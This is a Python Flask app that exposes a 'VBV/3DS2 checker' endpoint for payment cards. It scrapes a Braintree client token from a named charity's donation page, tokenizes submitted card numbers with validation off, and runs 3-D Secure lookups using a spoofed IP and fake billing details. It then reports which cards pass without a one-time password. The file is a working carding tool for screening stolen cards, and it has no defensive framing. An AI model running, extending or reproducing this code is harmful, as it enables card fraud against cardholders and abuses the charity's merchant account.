# app.py
from flask import Flask, request, jsonify
import requests, time, json, re, base64, random
from datetime import datetime
from faker import Faker
import traceback

app = Flask(__name__)
fake = Faker()

SITE_URL = "https://cllsupport.org.uk"
DONATE_URL = f"{SITE_URL}/donate/"
BRAINTREE_GRAPHQL = "https://payments.braintree-api.com/graphql"
BRAINTREE_API = "https://api.braintreegateway.com"

HEADERS = {
    "User-Agent": fake.user_agent(),
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "Accept-Language": "en-GB,en;q=0.9",
    "Cache-Control": "no-cache",
    "Pragma": "no-cache",
}

STATUS_MAP = {
    "authenticate_successful": "Passed",
    "authenticate_attempt_successful": "Passed",
    "challenge_required": "OTP Required",
    "authenticate_frictionless_failed": "OTP Required",
    "lookup_card_error": "OTP Required",
    "authenticate_rejected": "OTP Required",
    "lookup_error": "Error",
    "authenticate_unavailable": "OTP Required",
    "authenticate_error": "Error",
    "no_response": "Failed",
}

def detect_brand(cc):
    if cc.startswith("4"): return "VISA"
    if cc.startswith("5"): return "MASTERCARD"
    if cc.startswith("3"): return "AMEX"
    return "DISCOVER"

def extract_auth(session):
    for attempt in range(5):
        try:
            r = session.get(DONATE_URL, timeout=20)
            if 'clientToken' not in r.text and attempt > 0:
                session.cookies.clear()
                time.sleep(3)
                continue
            
            m = re.search(r'name="clientToken"\s+value="([^"]+)"', r.text)
            if not m: 
                m = re.search(r'var\s+wc_braintree_client_token\s*=\s*\["(.*?)"\]', r.text)
            if not m:
                auth_m = re.search(r'"authorizationFingerprint"\s*:\s*"([^"]+)"', r.text)
                merch_m = re.search(r'"merchantId"\s*:\s*"([^"]+)"', r.text)
                if auth_m:
                    auth = auth_m.group(1)
                    merch = merch_m.group(1) if merch_m else "dyb5fmjx5t5wxckj"
                    return auth, merch
            
            if m:
                decoded = base64.b64decode(m.group(1)).decode("utf-8")
                data = json.loads(decoded)
                auth = data.get("authorizationFingerprint", "")
                merch = data.get("merchantId", "")
                if auth and merch: 
                    return auth, merch
        except Exception as e:
            pass
        time.sleep(2)
    return None, None

def tokenize_card(session, auth, card_data):
    month, year = card_data["expiry"].split("/")
    if len(year) == 2: 
        year = "20" + year
    
    query = """mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
        tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 } }
    }"""
    
    variables = {
        "input": {
            "creditCard": {
                "number": card_data["number"], 
                "expirationMonth": month, 
                "expirationYear": year, 
                "cvv": card_data["cvv"]
            }, 
            "options": {"validate": False}
        }
    }
    
    h = {
        **HEADERS, 
        "Authorization": f"Bearer {auth}", 
        "Braintree-Version": "2018-05-10", 
        "Content-Type": "application/json"
    }
    
    body = {
        "clientSdkMetadata": {
            "source": "client", 
            "integration": "custom", 
            "sessionId": str(fake.uuid4())
        }, 
        "query": query, 
        "variables": variables, 
        "operationName": "TokenizeCreditCard"
    }
    
    resp = session.post(BRAINTREE_GRAPHQL, headers=h, json=body)
    data = resp.json()
    
    if "errors" in data: 
        return None, None, None
    
    token = data["data"]["tokenizeCreditCard"]["token"]
    cc = data["data"]["tokenizeCreditCard"]["creditCard"]
    return token, cc.get("last4", ""), cc.get("brandCode", "VISA")

def lookup_3ds(session, auth, merch, token, card_data):
    url = f"{BRAINTREE_API}/merchants/{merch}/client_api/v1/payment_methods/{token}/three_d_secure/lookup"
    
    payload = {
        "amount": "1.00", 
        "browserColorDepth": 24, 
        "browserJavaEnabled": False,
        "browserJavascriptEnabled": True, 
        "browserLanguage": "en-GB",
        "browserScreenHeight": 800, 
        "browserScreenWidth": 360,
        "browserTimeZone": -345, 
        "deviceChannel": "Browser",
        "additionalInfo": {
            "ipAddress": fake.ipv4(), 
            "billingLine1": "New York", 
            "billingCity": "New York", 
            "billingState": "NY", 
            "billingPostalCode": "10080", 
            "billingCountryCode": "US", 
            "billingPhoneNumber": "998773772", 
            "billingGivenName": "diwas", 
            "billingSurname": "Py", 
            "email": "diwasPy@gmail.com"
        },
        "bin": card_data["number"][:6], 
        "dfReferenceId": f"0_{fake.uuid4()}",
        "clientMetadata": {
            "requestedThreeDSecureVersion": "2", 
            "sdkVersion": "web/3.115.1", 
            "cardinalDeviceDataCollectionTimeElapsed": random.randint(400, 2000), 
            "issuerDeviceDataCollectionTimeElapsed": random.randint(800, 5000), 
            "issuerDeviceDataCollectionResult": True
        },
        "authorizationFingerprint": auth, 
        "braintreeLibraryVersion": "braintree/web/3.115.1",
        "_meta": {
            "merchantAppId": "cllsupport.org.uk", 
            "platform": "web", 
            "sdkVersion": "3.115.1", 
            "source": "client", 
            "integration": "custom", 
            "integrationType": "custom", 
            "sessionId": str(fake.uuid4())
        },
    }
    
    resp = session.post(url, headers={**HEADERS, "Content-Type": "application/json"}, json=payload, timeout=45)
    if resp.status_code in [200, 201] and resp.text.strip(): 
        return resp.json()
    return {}

def parse_status(lookup):
    try: 
        return lookup["paymentMethod"]["threeDSecureInfo"]["status"]
    except:
        lookup_str = json.dumps(lookup)
        for code in STATUS_MAP:
            if code in lookup_str: 
                return code
    return "no_response"

def get_enrolled_info(lookup, result_code):
    enrolled_raw = None
    try: 
        enrolled_raw = lookup["paymentMethod"]["threeDSecureInfo"]["enrolled"]
    except: 
        pass
    
    if enrolled_raw == "Y": 
        return "Y"
    elif enrolled_raw == "N": 
        return "N"
    elif enrolled_raw == "U": 
        return "U"
    
    enrolled_map = {
        "authenticate_successful": "Y",
        "authenticate_attempt_successful": "Y",
        "challenge_required": "Y",
        "authenticate_frictionless_failed": "Y",
        "lookup_card_error": "N",
        "authenticate_rejected": "N",
        "lookup_error": "N",
        "authenticate_unavailable": "N",
        "authenticate_error": "N",
        "no_response": "U"
    }
    return enrolled_map.get(result_code, "U")

def check_card(card_number, expiry_month, expiry_year, cvv):
    """
    Main function to check a card
    Returns dict with results
    """
    try:
        # Format card data
        full_card = card_number.replace(" ", "").replace("-", "")
        card_data = {
            "number": full_card,
            "expiry": f"{expiry_month.zfill(2)}/{expiry_year[-2:]}",
            "cvv": cvv
        }
        
        t0 = time.time()
        
        # Create session
        s = requests.Session()
        s.headers.update(HEADERS)
        s.cookies.set("cookie_test", "please_accept_for_session")
        s.cookies.set("civicAllowCookies", "yes")
        
        # Extract auth
        auth, merch = extract_auth(s)
        if not auth:
            return {
                "success": False,
                "error": "Auth failed",
                "Card": full_card
            }
        
        # Tokenize card
        token, last4, brand_code = tokenize_card(s, auth, card_data)
        if not token:
            return {
                "success": False,
                "error": "Token failed",
                "Card": full_card
            }
        
        # 3DS lookup
        lookup = lookup_3ds(s, auth, merch, token, card_data)
        result_code = parse_status(lookup)
        status = STATUS_MAP.get(result_code, "Unknown")
        enrolled_flag = get_enrolled_info(lookup, result_code)
        
        elapsed_time = time.time() - t0
        
        return {
            "success": True,
            "Card": full_card,
            "Response": result_code,
            "status": status,
            "enrolled_flag": enrolled_flag,
            "processing_time": f"{elapsed_time:.2f}s"
        }
        
    except Exception as e:
        return {
            "success": False,
            "error": str(e),
            "Card": card_number
        }

@app.route('/vbv', methods=['GET'])
def vbv_check():
    """
    API endpoint to check VBV/3DS2 status
    Usage: /vbv?cc=card_number|mm|yy|cvv
    Example: /vbv?cc=4496130001514478|08|26|123
    """
    cc_param = request.args.get('cc')
    
    if not cc_param:
        return jsonify({
            "success": False,
            "error": "Missing cc parameter",
            "usage": "/vbv?cc=card_number|mm|yy|cvv"
        }), 400
    
    # Parse card details
    parts = cc_param.split('|')
    if len(parts) < 4:
        return jsonify({
            "success": False,
            "error": "Invalid format. Expected: card_number|mm|yy|cvv"
        }), 400
    
    card_number = parts[0].strip()
    month = parts[1].strip()
    year = parts[2].strip()
    cvv = parts[3].strip()
    
    # Basic validation
    if not card_number.isdigit() or len(card_number) < 13:
        return jsonify({
            "success": False,
            "error": "Invalid card number"
        }), 400
    
    if not month.isdigit() or int(month) < 1 or int(month) > 12:
        return jsonify({
            "success": False,
            "error": "Invalid month"
        }), 400
    
    if not year.isdigit() or len(year) not in [2, 4]:
        return jsonify({
            "success": False,
            "error": "Invalid year (use 2 or 4 digits)"
        }), 400
    
    if not cvv.isdigit() or len(cvv) < 3:
        return jsonify({
            "success": False,
            "error": "Invalid CVV"
        }), 400
    
    # Process the check
    result = check_card(card_number, month, year, cvv)
    
    # Return appropriate status code
    if result.get("success"):
        return jsonify(result), 200
    else:
        return jsonify(result), 200  # Return 200 even for errors with success=false

@app.route('/health', methods=['GET'])
def health():
    """Health check endpoint"""
    return jsonify({
        "status": "healthy",
        "timestamp": datetime.now().isoformat()
    }), 200

@app.route('/', methods=['GET'])
def index():
    """API information"""
    return jsonify({
        "service": "Braintree 3DS2/VBV Checker API",
        "endpoint": "/vbv?cc=card|mm|yy|cvv",
        "example": "/vbv?cc=4496130001514478|08|26|123"
    }), 200

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=False)
